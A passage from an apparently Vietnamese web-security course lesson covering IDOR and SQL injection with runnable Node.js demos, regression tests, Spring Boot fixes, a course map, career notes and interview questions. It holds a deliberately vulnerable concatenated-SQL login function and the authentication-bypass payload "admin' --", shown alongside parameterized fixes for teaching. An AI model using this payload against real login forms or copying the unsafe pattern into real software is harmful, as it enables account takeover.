an -&gt; GET /api/bookings/101 =&gt; 200 {"id":"101","ownerId":"an","room":"Lab 302","note":"SWP391 demo rehearsal"}
an -&gt; GET /api/bookings/102 =&gt; 403 {"error":"FORBIDDEN_NOT_OWNER"}</div>
<p>Hãy đọc kỹ hai khối kết quả. Trước khi vá, <code>an</code> đã vượt qua bước xác thực (có <code>x-user-id: an</code>), nhưng chỉ cần sửa đúng một chữ số từ <code>101</code> sang <code>102</code> là nhận về mã <code>200</code> cùng ghi chú riêng tư và mã bí mật của <code>binh</code>. Chỉ thêm đúng 3 dòng kiểm <code>booking.ownerId !== userId</code>, yêu cầu đọc lén lập tức bị chặn bằng <code>403 FORBIDDEN_NOT_OWNER</code>, trong khi đơn <code>101</code> của chính <code>an</code> vẫn đọc bình thường. Lưu ý rằng cờ <code>checkOwner</code> trong script chỉ là công tắc minh hoạ để cùng một tệp chạy được hai trạng thái “trước khi vá” (<code>false</code>) và “sau khi vá” (<code>true</code>); ở code thật bạn bỏ hoàn toàn cờ này và luôn viết thẳng <code>if (booking.ownerId !== userId)</code> (như ở Bước 3 bên dưới). (Ngoài ra, trong ứng dụng thật, <code>userId</code> luôn phải lấy từ phiên đăng nhập hoặc JWT đã xác minh chữ ký ở server, không bao giờ tin header thô từ client — Chương 3 và Chương 4 sẽ hướng dẫn trọn vẹn phần này.)</p>
<p><strong>Trả 403 hay 404? (câu phỏng vấn rất hay gặp):</strong> Lưu ý rằng trả <code>403 FORBIDDEN_NOT_OWNER</code> đã chặn lộ dữ liệu, nhưng vẫn để lộ một thông tin phụ: bản ghi <code>102</code> <em>có tồn tại</em> (cho phép kẻ tấn công dò liệt kê các ID hợp lệ). Vì vậy, nhiều hệ thống thực tế — như GitHub với kho mã riêng tư — cố ý trả <code>404 NOT_FOUND</code> cho bản ghi của người khác để không phân biệt được “không tồn tại” với “không có quyền”; bài này chọn trả <code>403</code> để khi mới học bạn nhìn rõ sự khác nhau giữa lỗi bị chặn quyền sở hữu và lỗi sai đường dẫn.</p>

<h4>Bước 2 — Xem trước SQL Injection ngay bằng cơ sở dữ liệu SQLite trong RAM</h4>
<p>Bây giờ hãy biến phép ẩn dụ “viết lệnh đè lên tờ khai ngân hàng” thành code chạy thật bằng mô-đun <code>node:sqlite</code> có sẵn trong Node (không cần cài thêm máy chủ CSDL; chạy không cần cờ từ Node.js 22.13+ — nếu thấy dòng <code>ExperimentalWarning</code> in ra stderr là hoàn toàn bình thường; với Node 22.5–22.12 hãy thêm cờ <code>--experimental-sqlite</code>). Lưu thành tệp <code>02-sqli-xem-truoc.mjs</code> và chạy <code>node 02-sqli-xem-truoc.mjs</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 2: Xem trước SQL injection bằng node:sqlite có sẵn (CSDL trong RAM)</span>
import { DatabaseSync } from 'node:sqlite';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT, password TEXT, role TEXT);
  INSERT INTO users (username, password, role) VALUES
    ('admin', 'Sup3rS3cret!99', 'ADMIN'),
    ('an', 'an-pass-2026', 'STUDENT');
&#96;);

<span class="tok-comment">// CÓ LỖ: nối thẳng chuỗi người dùng nhập vào câu lệnh SQL</span>
function loginUnsafe(username, password) {
  const sql = &#96;SELECT id, username, role FROM users WHERE username = '&#36;{username}' AND password = '&#36;{password}'&#96;;
  return { sql, user: db.prepare(sql).get() ?? null };
}

<span class="tok-comment">// AN TOÀN: tách cấu trúc SQL khỏi dữ liệu bằng dấu ? (tham số hoá)</span>
function loginSafe(username, password) {
  const sql = 'SELECT id, username, role FROM users WHERE username = ? AND password = ?';
  return { sql, user: db.prepare(sql).get(username, password) ?? null };
}

const payloadUser = "admin' --";
const wrongPass = 'anything';

console.log('=== UNSAFE LOGIN (string concatenation) ===');
const r1 = loginUnsafe(payloadUser, wrongPass);
console.log('SQL executed:', r1.sql);
console.log('Result:', JSON.stringify(r1.user));

console.log('=== SAFE LOGIN (parameterized query) ===');
const r2 = loginSafe(payloadUser, wrongPass);
console.log('SQL template:', r2.sql);
console.log('Result with attack payload:', JSON.stringify(r2.user));
const r3 = loginSafe('an', 'an-pass-2026');
console.log('Result with valid student:', JSON.stringify(r3.user));
db.close();</code></pre>
<div class="out">=== UNSAFE LOGIN (string concatenation) ===
SQL executed: SELECT id, username, role FROM users WHERE username = 'admin' --' AND password = 'anything'
Result: {"id":1,"username":"admin","role":"ADMIN"}
=== SAFE LOGIN (parameterized query) ===
SQL template: SELECT id, username, role FROM users WHERE username = ? AND password = ?
Result with attack payload: null
Result with valid student: {"id":2,"username":"an","role":"STUDENT"}</div>
<p>Nhìn dòng <code>SQL executed</code>: kẻ xấu nhập <code>admin' --</code> vào ô tên đăng nhập. Dấu nháy đơn <code>'</code> đóng sớm chuỗi username, còn ký hiệu <code>--</code> biến toàn bộ phần <code>AND password = 'anything'</code> phía sau thành chú thích bị SQL bỏ qua! Kết quả là không cần biết mật khẩu vẫn đăng nhập thẳng vào tài khoản <code>ADMIN</code>. Ở hàm <code>loginSafe</code>, dấu <code>?</code> (truy vấn tham số hoá — <em>parameterized query</em>) buộc SQLite biên dịch khung câu lệnh <em>trước</em> rồi mới gắn chuỗi người dùng vào như dữ liệu thuần — nên nó đi tìm một tài khoản có tên đúng từng ký tự là <code>admin' --</code>, không thấy ai (<code>null</code>), còn tài khoản <code>an</code> nhập đúng mật khẩu vẫn vào bình thường. (Lưu ý: hệ thống thật không bao giờ lưu mật khẩu dạng chữ rõ; Chương 4 dạy băm mật khẩu bằng bcrypt/argon2, còn <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">Bài 1.1</a> đào sâu SQL injection với PostgreSQL và Prisma.)</p>

<h4>Bước 3 — Viết test hồi quy để lỗ hổng không bao giờ quay lại</h4>
<p>Vá xong một lần chưa đủ: hai tháng sau một bạn cùng nhóm sửa tính năng có thể vô tình xoá mất dòng kiểm quyền. Lưu tệp <code>03-regression-test.mjs</code> và chạy <code>node --test --test-reporter=spec 03-regression-test.mjs</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 3: Test hồi quy bảo mật bằng node:test + node:assert có sẵn</span>
import { describe, it } from 'node:test';
import assert from 'node:assert/strict';

const bookings = new Map([
  ['101', { id: '101', ownerId: 'an', room: 'Lab 302' }],
  ['102', { id: '102', ownerId: 'binh', room: 'Lab 405' }],
]);

function handleBookingRequest(req) {
  const userId = req.headers.get('x-user-id');
  if (!userId) return Response.json({ error: 'UNAUTHENTICATED' }, { status: 401 });

  const id = new URL(req.url).pathname.split('/').pop();
  const booking = bookings.get(id);
  if (!booking) return Response.json({ error: 'NOT_FOUND' }, { status: 404 });

  if (booking.ownerId !== userId) {
    return Response.json({ error: 'FORBIDDEN_NOT_OWNER' }, { status: 403 });
  }
  return Response.json(booking, { status: 200 });
}

describe('Booking API access control', () =&gt; {
  it('blocks anonymous requests with 401', () =&gt; {
    const res = handleBookingRequest(new Request('http://127.0.0.1:18502/api/bookings/101'));
    assert.equal(res.status, 401);
  });

  it('allows owner to read their own booking (200)', () =&gt; {
    const res = handleBookingRequest(
      new Request('http://127.0.0.1:18502/api/bookings/101', { headers: { 'x-user-id': 'an' } })
    );
    assert.equal(res.status, 200);
  });

  it('blocks another user from reading someone else booking (403)', () =&gt; {
    const res = handleBookingRequest(
      new Request('http://127.0.0.1:18502/api/bookings/102', { headers: { 'x-user-id': 'an' } })
    );
    assert.equal(res.status, 403);
  });
});</code></pre>
<div class="out">▶ Booking API access control
  ✔ blocks anonymous requests with 401 (17.571166ms)
  ✔ allows owner to read their own booking (200) (0.419667ms)
  ✔ blocks another user from reading someone else booking (403) (0.206667ms)
✔ Booking API access control (18.807958ms)
ℹ tests 3
ℹ suites 1
ℹ pass 3
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 92.633583</div>
<p>Ba phép kiểm chạy gọn trong chưa tới 100 mili-giây. Gắn bộ test này vào CI (GitHub Actions), hễ ai trong nhóm vô tình bỏ sót dòng kiểm chủ sở hữu là Pull Request báo đỏ ngay trước khi kịp gộp mã.</p>

<h4>Bên Spring Boot / Java viết thế nào?</h4>
<p>Nguyên lý bảo mật không đổi khi bạn chuyển từ Node.js sang Java/Spring Boot — chỉ khác cú pháp. Ở Spring Boot, bạn đối chiếu chủ sở hữu bản ghi với <code>Principal</code> (đối tượng đại diện cho người dùng đã xác thực trong Spring Security) rồi ném lỗi <code>403 Forbidden</code> khi không khớp, còn ở tầng truy vấn Spring Data JPA thì dùng tham số đặt tên (<code>:username</code>) thay vì nối chuỗi (đoạn này không chạy trong bài; cùng hành vi kiểm quyền sở hữu và tham số hoá như các demo Node.js ở trên):</p>
<pre><code class="language-java"><span class="tok-comment">// Kiểm quyền sở hữu ở Spring Boot controller / service (chặn IDOR)</span>
@GetMapping("/api/bookings/{id}")
public BookingDto getBooking(@PathVariable Long id, Principal principal) {
    Booking booking = bookingRepository.findById(id)
        .orElseThrow(() -&gt; new ResponseStatusException(HttpStatus.NOT_FOUND));

    if (!booking.getOwnerUsername().equals(principal.getName())) {
        throw new ResponseStatusException(HttpStatus.FORBIDDEN, "FORBIDDEN_NOT_OWNER");
    }
    return BookingDto.from(booking);
}

<span class="tok-comment">// Truy vấn tham số hoá với Spring Data JPA (chặn SQL/JPQL injection)</span>
@Query("SELECT u FROM User u WHERE u.username = :username")
Optional&lt;User&gt; findByUsername(@Param("username") String username);</code></pre>

<h3>Bảo mật web khác gì với các mảng lân cận — và cần biết gì trước?</h3>
<p>Người mới rất hay nhầm giữa năm sáu thuật ngữ bảo mật xuất hiện cùng lúc trên tin tuyển dụng. Bảng này đặt chúng cạnh nhau và chỉ rõ khoá tương ứng ngay trên web:</p>
<table>
  <thead>
    <tr><th>Mảng kiến thức</th><th>Trọng tâm chính</th><th>Quan hệ với Bảo mật web</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Bảo mật web (khoá này)</strong></td><td>Phòng và vá lỗ hổng bên trong ứng dụng web, API, trình duyệt và thư viện phụ thuộc</td><td>Kỹ năng hằng ngày của lập trình viên (OWASP Top 10, vá code, viết test)</td></tr>
    <tr><td><strong>Xác thực — Authentication</strong> (<a href="/courses/authentication">xem khoá</a>)</td><td>Luồng đăng nhập, OAuth 2.0 / OIDC, MFA, passkey, kiến trúc phiên/JWT</td><td>Đi sâu riêng một trụ cột; Chương 4 ở đây tập trung vào các lỗi tấn công xác thực</td></tr>
    <tr><td><strong>Mật mã ứng dụng — Applied Cryptography</strong> (<a href="/courses/applied-cryptography">xem khoá</a>)</td><td>Hàm băm, HMAC, AES, RSA/Ed25519, cơ chế bên trong TLS</td><td>Lớp toán học đứng sau HTTPS, chữ ký JWT và băm mật khẩu</td></tr>
    <tr><td><strong>An ninh mạng — Network Security</strong> (<a href="/courses/network-security">xem khoá</a>)</td><td>Tường lửa, VPN, phân đoạn mạng, kiến trúc Zero Trust</td><td>Bảo vệ vòng ngoài hạ tầng mạng; không tự sửa được lỗ hổng trong code API</td></tr>
    <tr><td><strong>DevSecOps</strong> (<a href="/courses/devsecops">xem khoá</a>)</td><td>Tự động hoá quét lỗ hổng, quét bí mật và cổng kiểm soát trong CI/CD</td><td>Đưa các phép kiểm bạn học ở đây vào chạy tự động trên mỗi commit và lần deploy</td></tr>
    <tr><td><strong>Blue Team &amp; SIEM</strong> (<a href="/courses/blue-team-siem">xem khoá</a>)</td><td>Gom log tập trung, luật cảnh báo, săn mối đe doạ, điều tra số</td><td>Phát hiện và điều tra tấn công trên toàn bộ hệ thống doanh nghiệp</td></tr>
    <tr><td><strong>Mô hình hoá mối đe doạ — Threat Modeling</strong> (<a href="/courses/threat-modeling">xem khoá</a>)</td><td>STRIDE, cây tấn công, thiết kế lớp phòng thủ trước khi viết code</td><td>Nhập môn tại Bài 0.2 của khoá này; đào sâu ở khoá chuyên biệt</td></tr>
    <tr><td><strong>Pentest (kiểm thử xâm nhập)</strong></td><td>Đóng vai kẻ tấn công theo hợp đồng uỷ quyền để tìm lỗ và viết báo cáo</td><td>Góc nhìn chuyên gia tấn công; khoá này tập trung góc nhìn người xây và vá</td></tr>
  </tbody>
</table>
<p><strong>Cần kiến thức nền gì trước?</strong> Biết cơ bản HTML/JavaScript/HTTP (<a href="/courses/web-foundations">Nền tảng Lập trình Web</a>), viết API đơn giản với <a href="/courses/nodejs">Node.js</a>, câu lệnh SQL cơ bản (<a href="/courses/postgresql">PostgreSQL</a>), <a href="/courses/git">Git</a> và <a href="/courses/docker">Docker</a> (dùng từ Bài 0.1 để chạy ứng dụng thử cục bộ). <strong>Điều quan trọng:</strong> khoá này được soạn <em>tự đủ từ con số 0</em> — mọi khái niệm dùng tới đều được giảng ngay tại chỗ; các đường dẫn sang khoá khác chỉ là tài liệu đọc thêm nếu bạn muốn đào sâu, không bắt buộc học trước mới theo được.</p>

<h3>Học xong làm được gì, nghề nghiệp nào — và những tổ chức lớn thật đang áp dụng</h3>
<p><strong>Học xong trọn 11 chương, bạn sẽ làm được những việc cụ thể này:</strong></p>
<ul>
  <li>Đọc bất kỳ kho mã Node.js, Express, Next.js hay Spring Boot nào và chỉ ra được các điểm rủi ro cao (injection, XSS, IDOR, mass assignment, upload nguy hiểm, SSRF, lộ bí mật) trước khi đưa lên production.</li>
  <li>Vá lỗ hổng đúng tận gốc (không vá chắp vá) và viết test hồi quy bảo mật chạy trong CI để lỗi không bao giờ quay lại.</li>
  <li>Tăng cứng (hardening) header bảo mật, cookie, CORS, CSP, luồng tải file lên và cây phụ thuộc npm trên hệ thống VPS/đám mây thật của mình.</li>
  <li>Tự thực hiện một lượt rà soát bảo mật cho đồ án SWP391 hoặc sản phẩm cá nhân và viết báo cáo bảo mật có bằng chứng, mức độ rủi ro và khuyến nghị sửa rõ ràng (Dự án cuối khoá Chương 11).</li>
  <li>Trả lời tự tin, mạch lạc các câu hỏi bảo mật trong buổi phỏng vấn OJT và vị trí fresher backend.</li>
</ul>
<p><strong>Lộ trình học ngay sau bài này và nhịp của từng chương:</strong> sau khi xong Bài 0.8 này, bạn đi tiếp <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">0.9</a> → <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">0.1</a> → <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">0.2</a> → <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a> (nộp đề tài dự án bạn đã chọn ở Mốc dự án 0) → <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4</a> (8 câu tình huống). Từ Chương 1 tới Chương 11, mỗi chương đều khép lại theo đúng nhịp: 4 bài học → <strong>Lab + Mốc dự án</strong> (<code>x.5</code>) → <strong>Quiz 8 câu</strong> (<code>x.6</code>).</p>
<p><strong>Các vị trí việc làm liên quan trực tiếp:</strong></p>
<div class="kv-grid">
  <div class="kv"><span class="k">Backend / Full-stack Developer vững bảo mật (hướng chính)</span><span class="v">Lợi thế lớn nhất khi đi OJT và xin việc fresher. Các dự án ngân hàng, ví điện tử, thương mại điện tử và khách hàng outsourcing rất đánh giá cao lập trình viên không tạo ra lỗi IDOR hay injection ngay lúc code.</span></div>
  <div class="kv"><span class="k">Application Security (AppSec) Engineer</span><span class="v">Đồng hành cùng đội phát triển để mô hình hoá mối đe doạ, rà soát code, vận hành công cụ <strong>SAST/DAST</strong> (SAST = quét mã nguồn tĩnh tìm lỗi trong code; DAST = quét ứng dụng đang chạy bằng request thử) và xử lý lỗ hổng. Phần lớn kỹ sư AppSec giỏi đều đi lên từ nền backend vững.</span></div>
  <div class="kv"><span class="k">DevSecOps Engineer</span><span class="v">Tích hợp quét bí mật, kiểm tra thư viện, tạo <strong>SBOM</strong> (Software Bill of Materials — bảng kê thành phần phần mềm liệt kê toàn bộ thư viện phụ thuộc) và tăng cứng container ngay vào pipeline GitHub Actions và Kubernetes.</span></div>
  <div class="kv"><span class="k">Security Engineer / Pentester</span><span class="v">Kiểm thử xâm nhập theo uỷ quyền hoặc phân loại lỗi bug bounty; hiểu sâu cách lập trình viên viết framework giúp tìm lỗi và giải thích cách vá sắc bén hơn hẳn.</span></div>
</div>
<p><strong>Những tổ chức và bộ tiêu chuẩn lớn thật đang áp dụng (có nguồn chính thống):</strong></p>
<ul>
  <li><strong>PCI DSS (Payment Card Industry Data Security Standard — chuẩn bảo mật dữ liệu ngành thẻ thanh toán, ràng buộc theo hợp đồng với ngân hàng và tổ chức thẻ chứ không phải đạo luật):</strong> Yêu cầu 6 (ví dụ Yêu cầu 6.2.4 ở bản 4.0) đòi hỏi các tổ chức xử lý thẻ phát triển phần mềm an toàn và chặn các tấn công web phổ biến như injection, XSS, phân quyền hỏng; OWASP Top 10 là tài liệu tham chiếu thường dùng khi triển khai.</li>
  <li><strong>NIST &amp; CISA:</strong> Viện Tiêu chuẩn và Công nghệ Quốc gia Hoa Kỳ (NIST) ban hành khung <strong>SSDF (SP 800-218 — Secure Software Development Framework)</strong> và vận hành cơ sở dữ liệu lỗ hổng quốc gia <strong>NVD</strong>; cơ quan an ninh mạng CISA triển khai sáng kiến <strong>Secure by Design</strong> yêu cầu đơn vị làm phần mềm loại bỏ cả lớp lỗ hổng ngay từ thiết kế mặc định.</li>
  <li><strong>Các tập đoàn công nghệ lớn vận hành chương trình AppSec &amp; Bug Bounty công khai:</strong> <strong>Google</strong> (Vulnerability Reward Program — VRP, ra mắt năm 2010), <strong>Microsoft</strong> (MSRC), <strong>GitHub</strong> và <strong>Shopify</strong> đều có đội bảo mật nội bộ hùng hậu nhưng vẫn trả thưởng công khai cho các lỗi ứng dụng web (IDOR, XSS, SSRF, vượt xác thực) vì mỗi ngày lập trình viên sản phẩm đều đẩy ra tính năng mới.</li>
  <li><strong>Các framework hiện đại tích hợp sẵn mặc định an toàn theo OWASP:</strong> React tự thoát ký tự (auto-escape) trong JSX để hạn chế XSS, Spring Security bật sẵn chống CSRF và header bảo mật ngay khi cài, còn ORM như Prisma mặc định dùng truy vấn tham số hoá.</li>
</ul>

<h3>Bản đồ khoá học &amp; học kèm khoá nào trên web</h3>
<p>Toàn bộ hành trình 12 phần của khoá, đi từ con số 0 tới dự án cuối khoá phá-và-vá 10 lỗ hổng:</p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">0</span><div class="lz-nbody"><div class="lz-ntitle">Mục 0 — Tư duy, vụ lộ lọt thật, phòng lab Docker &amp; mô hình mối đe doạ</div><div class="lz-nsub">Hình ảnh đời thường, lịch sử OWASP, dựng app thử OWASP Juice Shop trong Docker, nhập môn STRIDE trong 20 phút, Lab 0 + Quiz 0.</div></div></div>
  <div class="lz-node"><span class="lz-badge">1–2</span><div class="lz-nbody"><div class="lz-ntitle">Chương 1–2 — Injection &amp; Cross-Site Scripting (XSS)</div><div class="lz-nsub">SQL, NoSQL, chạy lệnh hệ thống, đi ngược thư mục, phòng thủ nhiều lớp; ba loại XSS, bẫy trong React/Next.js, DOMPurify và Content Security Policy (CSP).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3–4</span><div class="lz-nbody"><div class="lz-ntitle">Chương 3–4 — Phân quyền hỏng &amp; Xác thực phiên đăng nhập</div><div class="lz-nsub">IDOR/BOLA, RBAC ở server, gán hàng loạt, ma trận test quyền; băm mật khẩu bcrypt/argon2, cookie an toàn, bẫy JWT, chống dò mật khẩu và MFA.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5–6</span><div class="lz-nbody"><div class="lz-ntitle">Chương 5–6 — Phòng thủ trình duyệt, SSRF &amp; Tải file lên</div><div class="lz-nsub">CSRF và SameSite, cấu hình CORS sai, clickjacking, checklist header; SSRF tới metadata đám mây, upload R2/S3 an toàn, XXE/prototype pollution và ReDoS.</div></div></div>
  <div class="lz-node"><span class="lz-badge">7–8</span><div class="lz-nbody"><div class="lz-ntitle">Chương 7–8 — Bí mật &amp; Chuỗi cung ứng thư viện</div><div class="lz-nsub">.env và secret manager, lộ bí mật trong lịch sử Git (gitleaks), bí mật trong Docker/CI, bẫy NEXT_PUBLIC_; npm audit, gói độc, Dependabot và SBOM.</div></div></div>
  <div class="lz-node"><span class="lz-badge">9–10</span><div class="lz-nbody"><div class="lz-ntitle">Chương 9–10 — Log, Ứng phó sự cố &amp; Rà soát dự án</div><div class="lz-nsub">Ghi log không lộ token, phát hiện tấn công, ứng phó sự cố cho đội nhỏ, sao lưu chống ransomware; checklist Node+Next.js, ZAP/Semgrep/CodeQL và câu hỏi phỏng vấn.</div></div></div>
  <div class="lz-node"><span class="lz-badge">11</span><div class="lz-nbody"><div class="lz-ntitle">Chương 11 — Dự án cuối khoá: phá rồi vá ứng dụng 10 lỗ hổng</div><div class="lz-nsub">Tìm đủ 10 lỗ hổng cài sẵn trên app đặt lịch phòng khám, vá tận gốc, viết test hồi quy trong CI và hoàn thiện báo cáo bảo mật.</div></div></div>
</div>
<table>
  <thead>
    <tr><th>Giai đoạn</th><th>Khoá nên ghép trên web</th><th>Bổ trợ cho nhau chỗ nào</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Học trước (nếu cần ôn nền)</strong></td><td><a href="/courses/web-foundations">Nền tảng Lập trình Web</a> · <a href="/courses/nodejs">Node.js</a> · <a href="/courses/postgresql">PostgreSQL</a> · <a href="/courses/git">Git &amp; GitHub</a> · <a href="/courses/docker">Docker</a></td><td>Nắm chắc HTTP, Express, SQL, lịch sử Git và chạy mượt phòng lab Docker</td></tr>
    <tr><td><strong>Học song song (ghép trực tiếp)</strong></td><td><a href="/courses/authentication">Authentication</a> · <a href="/courses/prisma-orm">Prisma ORM</a> · <a href="/courses/nextjs">Next.js</a> · <a href="/courses/spring-boot">Spring Boot</a> · <a href="/courses/testing">Testing</a> · <a href="/courses/object-storage">Object Storage (R2)</a></td><td>Trùng khít bộ công nghệ thật bạn đang tăng cứng từ Chương 1 đến Chương 7</td></tr>
    <tr><td><strong>Học sau (đi chuyên sâu)</strong></td><td><a href="/courses/threat-modeling">Threat Modeling</a> · <a href="/courses/devsecops">DevSecOps</a> · <a href="/courses/applied-cryptography">Applied Cryptography</a> · <a href="/courses/network-security">Network Security</a> · <a href="/courses/cloud-container-security">Cloud &amp; K8s Security</a> · <a href="/courses/blue-team-siem">Blue Team &amp; SIEM</a> · <a href="/courses/incident-response">Incident Response</a> · <a href="/courses/privacy-data-law">Privacy &amp; Data Law</a></td><td>Mở rộng lên AppSec, DevSecOps, Blue Team hoặc thiết kế hệ thống an toàn</td></tr>
  </tbody>
</table>

<h3>Dự án xuyên suốt khoá — chọn đề tài để tăng cứng qua 11 chương</h3>
<p>Đọc lý thuyết chỉ giúp bạn biết tên lỗ hổng; tự tay tăng cứng một dự án thật tuần này qua tuần khác mới tạo thành phản xạ nghề nghiệp. Cuối mỗi chương, bài <strong>🧪 Lab + 🛠 Mốc dự án</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">0.3</a>, rồi <code>1.5</code> tới <a href="/courses/web-security/learn?lessonSlug=sec-11-5-lab">11.5</a>) sẽ hướng dẫn bạn áp đúng lớp phòng thủ của chương đó vào chính đề tài mình chọn, tiếp nối bằng bài <strong>Quiz 8 câu</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">0.4</a>, rồi <code>1.6</code> tới <a href="/courses/web-security/learn?lessonSlug=sec-11-6-quiz">11.6</a>) — cuối khoá có ngay một sản phẩm đã tăng cứng kèm báo cáo bảo mật để đưa vào CV và bảo vệ khi phỏng vấn.</p>
<p>Hãy chọn một trong sáu đề tài gợi ý dưới đây, hoặc tự đề xuất đề tài của riêng bạn:</p>
<table>
  <thead>
    <tr><th>#</th><th>Đề tài gợi ý</th><th>Bài toán bảo mật nổi bật bạn sẽ giải</th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><strong>LabFlow — API đặt phòng lab &amp; mượn thiết bị trường học</strong></td><td>Phân vai sinh viên/giảng viên/admin (RBAC), chặn IDOR trên đơn đặt, bảo vệ trạng thái duyệt, upload biên bản PDF</td></tr>
    <tr><td>2</td><td><strong>MiniLMS — Web bán khoá học mini &amp; cổng nộp bài tập</strong></td><td>Kiểm quyền truy cập bài giảng trả phí, chặn Stored XSS ở bình luận, upload ZIP/PDF an toàn, giữ kín bí mật</td></tr>
    <tr><td>3</td><td><strong>CampusWallet — Ví điểm thưởng &amp; thanh toán nội bộ thử nghiệm</strong></td><td>Phân quyền chuyển điểm, chống sửa tham số giá/số tiền, xác minh chữ ký webhook, ghi nhật ký kiểm toán</td></tr>
    <tr><td>4</td><td><strong>StudyHub — Mạng xã hội hỏi-đáp &amp; chia sẻ ghi chú Markdown</strong></td><td>Làm sạch Markdown người dùng (DOMPurify), cấu hình CSP chặt, kiểm quyền riêng tư khi chặn người dùng, chống dò mật khẩu</td></tr>
    <tr><td>5</td><td><strong>ClinicDesk — Cổng đặt lịch khám &amp; hồ sơ phòng khám nhỏ</strong></td><td>Kiểm quyền nghiêm ngặt theo từng hồ sơ bệnh nhân, tuyệt đối không lộ dữ liệu nhạy cảm ra log, thu hồi phiên khi đổi mật khẩu</td></tr>
    <tr><td>6</td><td><strong>TeamVault — Kho chia sẻ tài liệu &amp; đính kèm cho đồ án nhóm</strong></td><td>Tăng cứng upload URL ký sẵn R2/S3, chặn chạy HTML/SVG, chống SSRF khi nhập link ngoài, liên kết chia sẻ có hạn</td></tr>
    <tr><td>7</td><td><strong>Ô tự chọn — Đề tài riêng của bạn</strong></td><td>Dùng chính đồ án SWP391 hoặc sản phẩm cá nhân của bạn (cần có ít nhất 2 vai trò người dùng, 1 CSDL và 1 luồng dữ liệu nhạy cảm)</td></tr>
  </tbody>
</table>
<div class="callout ok"><strong>Việc cần làm ngay:</strong> chọn một trong 6 đề tài trên (hoặc ghi đề tài riêng của bạn) và <strong>hãy đăng ký đề tài dự án cuối khoá của bạn ở bên dưới</strong> — bạn sẽ nộp chính thức đề tài đã chọn trong mục Mốc dự án của <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a> trước khi làm <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4</a>.</div>

<h3>Ở công ty làm thế nào</h3>
<p>Các đội kỹ thuật bài bản không đợi đến sát ngày ra mắt mới nhờ pentester vào quét lỗi. Họ áp dụng nguyên tắc <strong>Shift Left (dịch sang trái)</strong> — bắt lỗi bảo mật ngay từ lúc thiết kế và duyệt Pull Request, khi việc sửa chỉ tốn mười phút thay vì phải xử lý sự cố khẩn cấp lúc nửa đêm:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">1 · Thiết kế</span><span class="lz-t">Soi rủi ro nhanh</span><span class="lz-d">Trước khi code một API mới, hỏi ngay: ai được gọi nó, dữ liệu chưa tin nào đi vào, và kịch bản lạm dụng tệ nhất là gì?</span></div>
  <div class="lz-step"><span class="lz-k">2 · Viết code</span><span class="lz-t">Mặc định an toàn</span><span class="lz-d">Dùng truy vấn tham số hoá/ORM, kiểm quyền sở hữu ở server và đọc bí mật từ biến môi trường ngay từ dòng đầu.</span></div>
  <div class="lz-step"><span class="lz-k">3 · Review PR</span><span class="lz-t">Checklist 4 câu vàng</span><span class="lz-d">Người duyệt soi: đầu vào đã kiểm/tham số hoá chưa? Đã kiểm quyền sở hữu chưa? Có lỡ commit bí mật không? Có test chặn lỗi chưa?</span></div>
  <div class="lz-step"><span class="lz-k">4 · CI tự động</span><span class="lz-t">Cổng kiểm soát tự động</span><span class="lz-d">GitHub Actions tự chạy test hồi quy phân quyền, quét bí mật (gitleaks), kiểm thư viện (npm audit) và quét mã tĩnh SAST (Semgrep/CodeQL).</span></div>
  <div class="lz-step"><span class="lz-k">5 · Vận hành</span><span class="lz-t">Giám sát &amp; xoay khoá</span><span class="lz-d">Theo dõi đột biến lỗi 401/403 và quét đường dẫn, giữ log sạch bí mật, diễn tập xoay khoá và khôi phục bản sao lưu.</span></div>
</div>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p>Khi phỏng vấn thực tập OJT hoặc fresher backend (Node.js hay Spring Boot), nhà tuyển dụng hiếm khi bắt bạn tự viết công cụ tấn công. Họ kiểm xem bạn có hiểu bản chất lỗ hổng và biết cách viết code chặn nó hay không:</p>
<ol>
  <li><strong>“Authentication (xác thực) khác Authorization (phân quyền) ở đâu? Hãy lấy một ví dụ lỗ hổng xảy ra khi có cái đầu mà thiếu cái sau.”</strong><br><em>Khung trả lời gọn, ăn điểm:</em> Authentication xác minh <em>bạn là ai</em> (qua phiên đăng nhập hoặc JWT — thiếu thì trả <code>401 Unauthorized</code>). Authorization kiểm <em>bạn được phép làm gì trên tài nguyên nào</em> (không đủ quyền thì trả <code>403 Forbidden</code>). Nếu tuyến <code>GET /api/bookings/:id</code> kiểm đăng nhập nhưng quên kiểm <code>booking.ownerId === req.user.id</code>, bất kỳ ai đã đăng nhập cũng đổi ID để xem đơn của người khác — đó chính là lỗ hổng IDOR / Broken Access Control, đứng số 1 ở cả OWASP Top 10:2021 lẫn 2025.</li>
